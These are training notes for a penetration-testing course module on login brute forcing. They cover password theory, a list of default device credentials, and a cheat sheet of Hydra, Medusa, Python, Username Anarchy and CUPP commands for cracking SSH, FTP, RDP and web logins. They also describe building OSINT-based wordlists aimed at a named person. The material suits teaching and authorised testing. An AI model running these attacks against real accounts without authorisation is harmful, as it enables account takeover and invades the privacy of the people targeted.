---
title: "Login Brute Forcing"
description: "CPTS field notes for HTB Academy module 16, Login Brute Forcing: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Brute forcing is trial-and-error credential guessing against an authentication mechanism. The module builds from theory (why brute forcing works, the math behind search-space size, password security fundamentals) up through practical tooling: a hand-rolled Python script against a 4-digit PIN endpoint, a dictionary-attack Python script, Hydra and Medusa for network/HTTP services, Basic HTTP Auth, custom login forms (`http-post-form`), and OSINT-driven custom wordlist/username generation (Username Anarchy + CUPP) combined with policy-aware `grep` filtering. Two skills assessments chain these together (brute-force to get a username, then brute-force again to get in).

## Key Concepts
- **Factors affecting brute-force feasibility**: password/key complexity, attacker's available computational power, and defensive controls (lockout policy, rate limiting, CAPTCHA, MFA) in place.
- **6-step brute-force loop**: Start -> Generate Possible Combination -> Apply Combination -> Check if Successful -> Access Granted (success) / repeat (failure) -> End.
- **Brute-force taxonomy** (what to use when):
  - *Simple brute force*: try every character combination; use when nothing is known about the password.
  - *Dictionary attack*: precompiled common-password list; use when the password is likely weak/common.
  - *Hybrid attack*: dictionary + brute-force mutation (append numbers/symbols, increment years); use when passwords are "common word + tweak," e.g. forced periodic password changes that breed patterns like `Summer2023` -> `Summer2023!` -> `Summer2024`.
  - *Credential stuffing*: replay leaked username:password pairs from one breach against other, unrelated services; relies entirely on password reuse. Automated, often mimics normal user behavior to dodge detection.
  - *Password spraying*: a few common passwords tried across MANY usernames (not many passwords against one account); use specifically to avoid per-account lockout thresholds.
  - *Rainbow table attack*: precomputed hash->plaintext tables; use for offline hash cracking at scale (storage-for-speed tradeoff).
  - *Reverse brute force*: one known/confirmed-valid password tried against many different usernames; distinct from spraying in that the password is already known to work somewhere (e.g. from a previous breach), not just "commonly used."
  - *Distributed brute force*: split work across multiple machines/GPUs to parallelize; use when a single host's compute isn't enough for a complex target.
- **The math**: possible combinations = (character set size)^(password length). A 6-char lowercase-only password = 26^6 ≈ 308M combos; 8-char lowercase = 26^8 ≈ 208B; 8-char mixed-case = 52^8 ≈ 53.5T; 12-char full ASCII = 94^12 ≈ 4.76×10^23. Cracking time scales with both search-space size and attacker hardware: a basic computer (~1M guesses/sec) needs ~6.92 years for an 8-char alphanumeric password, while a supercomputer (~1T guesses/sec) still needs ~15,000 years for a 12-char full-ASCII password. This is why length matters more than raw complexity past a point, and why default/weak passwords are "low-hanging fruit" that skip the math entirely.
- **NIST-style strong password guidance**: length (12+ chars, the single biggest lever), complexity (character-type diversity still helps resist guessing even though NIST now emphasizes length/passphrases over forced complexity), uniqueness (no reuse across accounts, one breach shouldn't cascade), randomness (no dictionary words/personal info, avoids wordlist hits).
- **Common password weaknesses**: short passwords (`<8` chars), dictionary words/names/phrases, personal info (birthdates, pet names, publicly scrapeable from social media), reused passwords, predictable patterns/substitutions (`qwerty`, `p@ssw0rd`).
- **Password policies**: orgs enforce min length, complexity, expiration, and history (can't reuse last N passwords): but overly strict policies can backfire into poor practices (sticky notes, minor variants), so usability must be balanced against security.
- **Default credentials**: a huge class of real-world findings: many devices ship with widely-known defaults (Linksys `admin:admin`, D-Link `admin:admin`, Netgear `admin:password`, TP-Link `admin:admin`, Cisco `cisco:cisco`, Asus `admin:admin`, Belkin `admin:password`, Zyxel `admin:1234`, Samsung SmartCam `admin:4321`, Hikvision DVR `admin:12345`, Axis IP Camera `root:pass`, Ubiquiti UniFi `ubnt:ubnt`, Canon Printer `admin:admin`, Honeywell Thermostat `admin:1234`, Panasonic DVR `admin:12345`) that are never changed. Default *usernames* alone (`admin`, `root`, `user`) are a major vulnerability even after the password is changed; they halve the attacker's work by removing username guessing entirely. SecLists maintains `top-usernames-shortlist.txt` for this.
- **Brute forcing in pentesting**: typically used when other avenues are exhausted (no exploitable vuln found), when password policies are weak/absent, or when specific high-value accounts are targeted deliberately.
- **Basic HTTP Authentication**: challenge-response: accessing a protected resource gets a `401 Unauthorized` + `WWW-Authenticate` header, prompting a login dialog; the browser then Base64-encodes `username:password` and sends it as `Authorization: Basic <encoded>` on subsequent requests. Base64 is *encoding*, not encryption; trivially reversible, so Basic Auth should only run over HTTPS. Hydra's `http-get` module targets this directly.
- **Custom login forms**: under the hood, just an HTML `<form method="post">` that POSTs `username`/`password` (or whatever field names the devs chose) as `application/x-www-form-urlencoded` body data to some endpoint. Recon steps to learn the exact field names/path before attacking: manual "View Source"/Inspect on the form, browser DevTools Network tab (submit one test login, inspect the captured POST request/response), or full proxy interception (Burp/ZAP) for complex cases (hidden fields, CSRF tokens, multi-step auth).
- **Hydra's `http-post-form` condition string**: format is `"path:params:condition"`. Hydra needs ONE way to tell success from failure per attempt:
  - `F=<string>` (failure condition, most common): Hydra treats a response containing this string (e.g. "Invalid credentials") as a failed attempt; anything else is flagged as a potential success.
  - `S=<string or status code>` (success condition): e.g. `S=302` for a redirect-on-success pattern, or `S=Dashboard`/`S=Welcome` if success displays specific content.
  - Getting this condition string wrong (e.g. matching text that's always present) makes every attempt look like a success OR a failure: always verify manually with one known-good/known-bad credential pair before mass-running.
- **Hydra vs Medusa**: both are fast, modular, parallel network login crackers supporting many protocols (FTP, SSH, HTTP forms/Basic Auth, RDP, MySQL/MSSQL, SMTP/POP3/IMAP, VNC, Telnet, SVN). Functionally similar: pick whichever has better module support/stability for the target service, or whichever the engagement/exam expects. Medusa's `-e ns` flag is a handy quick check for empty passwords (`n`) and username-as-password (`s`) across a service.
- **Pivoting after an initial brute-force win**: once in via one cracked service (e.g. SSH), use `netstat -tulpn | grep LISTEN` and `nmap localhost` from inside the session to discover other locally-listening services (e.g. FTP on 21) that might be brute-forceable next: directory structure hints (e.g. a `/home/ftpuser` folder) can even suggest the next username to try.
- **Username generation (Username Anarchy)**: Ruby tool (`git clone` + run) that expands a real name into the dozens of username formats real organizations actually use: `first`, `firstlast`, `first.last`, `flast`, `lfirst`, `first1` (with trailing number variants), `FLast`, etc. (`./username-anarchy -l` lists all plugins). Pairs naturally with password spraying once you have a staff/employee list from OSINT.
- **Password-list generation (CUPP)**: builds a personalized candidate wordlist from OSINT gathered about a specific target individual: name, nickname, birthdate, partner's name/birthdate, pet's name, company, interests/keywords, favorite colors; then mutates all of it (original/capitalized/reversed, concatenations, appended special chars/numbers, leetspeak substitutions, combined mutations). Interactive mode: `cupp -i`. Far more effective against a *specific* target than any generic wordlist, but only as good as the OSINT fed into it (social media, company sites, public records, news/blogs are the usual sources).
- **Password-policy-aware filtering**: once a target's password complexity policy is known (min length, character classes required, special-char count), pre-filter a wordlist with chained `grep -E` so every attempt actually satisfies the policy: this can shrink a 10,000-line list to under 100 candidates, or a CUPP-generated ~46,790-word list down to ~7,900; avoiding wasted attempts (or triggering lockouts) on guesses the policy would reject outright.

## Tools & Commands
Official module cheatsheet plus commands demonstrated across all sections:

### Hydra

```
hydra [-l LOGIN | -L FILE] [-p PASS | -P FILE] [-t TASKS] [-f] [-s PORT] [-v|-V] [-C FILE] MODULE [service://server[:PORT]/OPT]
hydra -l admin -P /path/to/password_list.txt ftp://192.168.1.100                    # FTP brute force
hydra -l root -P /path/to/password_list.txt ssh://192.168.1.100                     # SSH brute force
hydra -l admin -P /path/to/password_list.txt 127.0.0.1 http-post-form "/login.php:user=^USER^&pass=^PASS^:F=incorrect"   # HTTP POST form brute force
hydra -L usernames.txt -P passwords.txt www.example.com http-get                    # Basic HTTP Auth, multiple users
hydra -l root -p toor -M targets.txt ssh                                            # same creds against a LIST of target IPs
hydra -L usernames.txt -P passwords.txt -s 2121 -V ftp.example.com ftp              # non-standard port + verbose
hydra -l admin -P passwords.txt www.example.com http-post-form "/login:user=^USER^&pass=^PASS^:S=302"   # success condition instead of failure
hydra -l administrator -x 6:8:abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 192.168.1.100 rdp   # pure brute force, no wordlist (-x min:max:charset)
hydra -l basic-auth-user -P 2023-200_most_used_passwords.txt 127.0.0.1 http-get / -s 81   # Basic Auth on non-default port
hydra -L top-usernames-shortlist.txt -P 2023-200_most_used_passwords.txt -f IP -s 5000 http-post-form "/:username=^USER^&password=^PASS^:F=Invalid credentials"   # full login-form attack
```

### Medusa

```
medusa [-h host | -H file] [-u username | -U file] [-p password | -P file] -M module [-m "MODULE_OPTION"] [-t TASKS] [-f|-F] [-n PORT] [-v LEVEL]
medusa -h 192.168.1.100 -u admin -P passwords.txt -M ssh                            # SSH brute force
medusa -H targets.txt -U usernames.txt -P passwords.txt -M ftp -t 5                 # multi-host, FTP, 5 parallel threads
medusa -h 192.168.1.100 -u admin -P passwords.txt -M rdp                            # RDP brute force
medusa -H web_servers.txt -U usernames.txt -P passwords.txt -M http -m GET          # HTTP Basic Auth, multiple web servers
medusa -h 192.168.1.100 -u admin -P passwords.txt -M ssh -f                         # stop after first valid SSH login found (current host)
medusa -h 10.0.0.5 -U usernames.txt -e ns -M service_name                           # check empty (n) + username-as-password (s) quickly
medusa -M http -m "POST /login.php HTTP/1.1\r\nContent-Length: 30\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nusername=^USER^&password=^PASS^"   # raw HTTP module option
```

### Pivoting after a brute-force win (inside an SSH/other session)

```
netstat -tulpn | grep LISTEN                                 # find other locally-listening services
nmap localhost                                                # confirm what service is running on a discovered port
ftp ftp://ftpuser:<PASSWORD>@localhost                        # connect with cracked FTP creds; then `get flag.txt`
```

### Custom PIN/4-digit brute force (hand-rolled Python example)

```
for pin in range(10000):
    formatted_pin = f"{pin:04d}"
    response = requests.get(f"http://{ip}:{port}/pin?pin={formatted_pin}")
    if response.ok and 'flag' in response.json(): break
```

### Dictionary attack (hand-rolled Python example)

```
passwords = requests.get("https://.../500-worst-passwords.txt").text.splitlines()
for password in passwords:
    response = requests.post(f"http://{ip}:{port}/dictionary", data={'password': password})
    if response.ok and 'flag' in response.json(): break
```

### Username generation (Username Anarchy)

```
sudo apt install ruby -y && git clone https://github.com/urbanadventurer/username-anarchy.git
./username-anarchy -l                                       # list available format plugins
./username-anarchy Jane Smith > jane_smith_usernames.txt    # generate likely username formats for a name
username-anarchy -i names.txt                                # bulk from a file (space/CSV/TAB delimited)
username-anarchy -a --country us                             # auto-generate using a common-names dataset
username-anarchy -f format1,format2                           # use specific format plugins only
username-anarchy -@ example.com                               # append @example.com suffix
username-anarchy --case-insensitive                           # lowercase output
```

### Custom password wordlist generation (CUPP)

```
sudo apt install cupp -y
cupp -i                                                     # interactive mode, build from OSINT about a target
cupp -w profiles.txt                                        # generate from a predefined profile file
cupp -l                                                      # download popular lists (e.g. rockyou.txt)
```

### Password-policy-aware wordlist filtering (grep)

```
grep -E '^.{8,}$' wordlist.txt                               # minimum length 8
grep -E '[A-Z]' wordlist.txt                                 # must contain an uppercase letter
grep -E '[a-z]' wordlist.txt                                 # must contain a lowercase letter
grep -E '[0-9]' wordlist.txt                                 # must contain a digit
grep -E '([!@#$%^&*].*){2,}' wordlist.txt                    # must contain at least TWO special chars from a set
grep -E '(.)\1' wordlist.txt                                  # (to EXCLUDE) matches consecutive repeated characters
grep -v -i 'password' wordlist.txt                            # exclude lines containing "password" (case-insensitive)
grep -v -f dictionary.txt wordlist.txt                        # exclude anything matching a dictionary word list
grep -E '^.{8,}$' wordlist.txt | grep -E '[A-Z]' | grep -E '[a-z]' | grep -E '[0-9]'   # chain filters to satisfy multiple policy rules at once
wc -l darkweb2017-number.txt                                  # check how much the filtering chain narrowed the list
```

## Enumeration
Recon before brute forcing: confirm default credentials for identified devices/services first; manually inspect login forms (View Source, DevTools Network tab, or full proxy interception) to learn exact field names, submission path, and method (GET/POST); gather OSINT on named individuals for Username Anarchy/CUPP input; identify any stated/discoverable password policy so wordlists can be pre-filtered with `grep` before attacking.

## Exploitation / Technique Walkthrough
1. Try default credentials for any identified device/service first (fastest possible win, zero risk of lockout).
2. If a staff/user list exists, generate likely usernames (Username Anarchy); if targeting a specific individual, gather OSINT and feed it to CUPP for a personalized password list.
3. Recon the actual auth mechanism: Basic Auth (`WWW-Authenticate`/`Authorization: Basic`) vs a custom login form (inspect HTML/DevTools/proxy to get exact field names + path + success/failure indicator).
4. Choose attack type based on what's known: dictionary/hybrid for unknown passwords, spraying if lockout policy is strict, credential stuffing if breach data is available, reverse brute force if a password is already confirmed valid elsewhere.
5. Filter candidate wordlists against the known password policy (chained `grep -E`) to avoid wasted/lockout-risking attempts.
6. Run Hydra (`http-get`, `http-post-form`, `ssh`, `ftp`, etc.) or Medusa against the target service/protocol with the filtered username/password lists; verify the `F=`/`S=` condition string manually with one known-good/known-bad pair first.
7. After an initial win, pivot: use `netstat`/`nmap` from inside the compromised session to find other locally-listening services worth brute-forcing next.

## Privilege Escalation Notes
Not directly applicable: this module is about gaining initial authenticated access (not privilege escalation), which then feeds into post-auth enumeration/privesc covered in other modules.

## Cheat Sheet / Quick Reference
- Always check default creds before brute forcing: free win, zero risk of lockout.
- Prefer password spraying over classic brute force whenever an account-lockout policy is in play (few passwords, many accounts, not the reverse).
- A 4-digit PIN (10,000 combos) or weak numeric ID is trivially brute-forceable with a simple `for` loop: don't over-tool simple cases.
- Pre-filter wordlists against the known password policy with chained `grep -E` commands: saves huge amounts of wasted attempts (can cut a 10k list to under 100 entries).
- Hydra's `http-post-form` module needs an exact failure (`F=`) or success (`S=`) string/status to distinguish outcomes: get this right (verify manually first) or every attempt looks like a failure/success.
- Username Anarchy + CUPP is the targeted-attack combo: real name -> likely usernames, OSINT profile -> likely passwords, then `grep`-filter the password list against any known policy before running Hydra.
- After cracking one service, pivot inside the session (`netstat -tulpn`, `nmap localhost`) to find other brute-forceable services rather than assuming the job is done.

## Related HTB Machines / Labs
- Module's own two-part Skills Assessment: Part 1 brute-forces a login to obtain a username; Part 2 uses that username to brute-force a second target instance.
- The in-module SSH->FTP pivot exercise (Medusa SSH crack -> `netstat`/`nmap` discovery -> Medusa FTP crack -> flag retrieval) mirrors real multi-service lateral movement.

## Gotchas & Lessons Learned
- Account lockout policies make blind brute forcing risky on real engagements: always confirm lockout threshold and prefer spraying with long delays; document any lockouts caused.
- Hydra's HTTP form syntax (`user=^USER^&pass=^PASS^:F=<failure-string>` or `S=<success-string/code>`) is easy to get wrong: test with one known-good/known-bad credential pair manually first to confirm the condition before mass-running.
- Basic HTTP Auth credentials are only Base64-*encoded*, not encrypted: trivially recoverable if intercepted over plain HTTP.
- Generic wordlists (rockyou, SecLists) are inefficient against a specific, security-aware target; OSINT-driven custom lists (Username Anarchy + CUPP) dramatically outperform them for targeted attacks: but are only as good as the OSINT fed in.
- A discovered directory name (e.g. `/home/ftpuser`) or other environmental hint can be a free username guess: don't rely only on wordlists when you're already inside a system.
